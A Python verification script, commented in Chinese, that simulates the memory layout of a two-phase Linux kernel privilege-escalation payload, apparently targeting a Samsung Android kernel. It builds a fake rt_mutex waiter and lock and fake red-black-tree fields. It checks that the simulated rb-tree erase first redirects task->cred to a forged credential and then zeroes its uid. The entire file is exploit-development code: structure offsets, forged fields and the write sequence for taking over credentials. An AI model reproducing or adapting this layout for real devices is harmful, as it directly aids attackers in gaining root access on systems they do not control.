#!/usr/bin/env python3
"""两次 erase 的布局自检（A369）
模拟 gl12_c1q.c 的 FX1 两阶段 payload 与 rt_mutex_adjust_prio_chain 的 [7] dequeue，
核对：waiter 字段、假锁字段、case1 的两个写点、以及 phase2 之后 fake_cred.uid == 0。
"""
BITS   = 0x1000000          # 任意基准（相对关系才是重点）
WAITER = BITS + 0x08
LK     = BITS + 0x50
FAKECR = BITS + 0xc0
TASK   = 0xffffffc001234600  # 假装 g_task（线性映射，高 32 位 = 0xffffffc0，与 defex 打出的 uid=-64 一致）

MEM = {}                                # 稀疏内存：地址 -> 字节
def put(a, v, n=8):
    bs = (v & ((1 << (8*n)) - 1)).to_bytes(n, 'little')
    for i, b in enumerate(bs): MEM[a + i] = bytes([b])
def get(a, n=8):
    out = bytearray(n)
    for i in range(n):
        b = MEM.get(a + i)
        if b is not None: out[i] = b[0]
    return int.from_bytes(out, 'little')

# ---------- phase 1：装 fake cred ----------
put(BITS+0x08, (TASK + 0x7f8 - 8) | 0)      # parent_color = target-8, RED(bit0=0)
put(BITS+0x10, FAKECR)                      # rb_right = child = fake cred
put(BITS+0x18, 0)                           # rb_left
put(BITS+0x20, 0); put(BITS+0x28, 0); put(BITS+0x30, 0)
put(BITS+0x38, TASK)                        # waiter->task
put(BITS+0x40, LK)                          # waiter->lock
put(BITS+0x48, 110, 4)                      # prio
put(BITS+0x50, 0)                           # deadline / lock.wait_lock
put(BITS+0x58, 0)
put(BITS+0x60, 0)                           # lock.waiters.rb_root.rb_node
put(BITS+0x68, WAITER)                      # lock.waiters.rb_leftmost
put(BITS+0x70, 0)                           # lock.owner = 0
ok = []
ok.append(("waiter@bits+0x08",  get(BITS+0x08) == TASK + 0x7f8 - 8))
ok.append(("child=fakecred",     get(BITS+0x10) == FAKECR))
ok.append(("lock fields zero",   get(BITS+0x50)==0 and get(BITS+0x60)==0 and get(BITS+0x70)==0))
ok.append(("leftmost=waiter",    get(BITS+0x68) == WAITER))

# [7] case1（child != 0）：*(target)=child; *(child)=pc
pc = get(BITS+0x08); target = TASK + 0x7f8; child = get(BITS+0x10)
assert pc & 3 == 0, "parent 未对齐"
mem_target = child                    # fake cred 区
uid_addr = mem_target + 4
put(target, child)                    # task->cred = fake cred
put(child, pc)                        # clobber: usage+uid = pc
uid_after_p1 = get(uid_addr, 4)
ok.append(("cred 装上",          get(target) == FAKECR))
ok.append(("p1 后 uid=-64",      uid_after_p1 == (pc >> 32)))   # 0xffffffc0

# ---------- phase 2：NULL 写 fake_cred+4 ----------
put(BITS+0x08, (FAKECR + 4) - 8)            # parent = bits+0xbc, RED
put(BITS+0x10, 0)                           # child = NULL
put(BITS+0x18, 0)
put(BITS+0x38, TASK); put(BITS+0x40, LK); put(BITS+0x48, 110, 4)
put(BITS+0x50, 0); put(BITS+0x58, 0); put(BITS+0x60, 0)
put(BITS+0x68, WAITER); put(BITS+0x70, 0)
ok.append(("p2 parent=fakecred+4-8", get(BITS+0x08) == FAKECR + 4 - 8))
ok.append(("p2 child=NULL",          get(BITS+0x10) == 0))

# [7] case1（child == 0, RED ⇒ rebalance=NULL）：*(target)=0
pc2 = get(BITS+0x08); parent2 = pc2 & ~3
assert parent2 == FAKECR + 4 - 8
put(parent2 + 8, 0)                         # __rb_change_child: parent->rb_right = NULL
uid_after_p2 = get(uid_addr, 4)
ok.append(("p2 后 uid=0",        uid_after_p2 == 0))

for name, good in ok:
    print(("PASS " if good else "FAIL ") + name)
print("uid after phase1 = %#x (期望 0xffffffc0)" % uid_after_p1)
print("uid after phase2 = %#x (期望 0)" % uid_after_p2)
raise SystemExit(0 if all(g for _, g in ok) else 1)
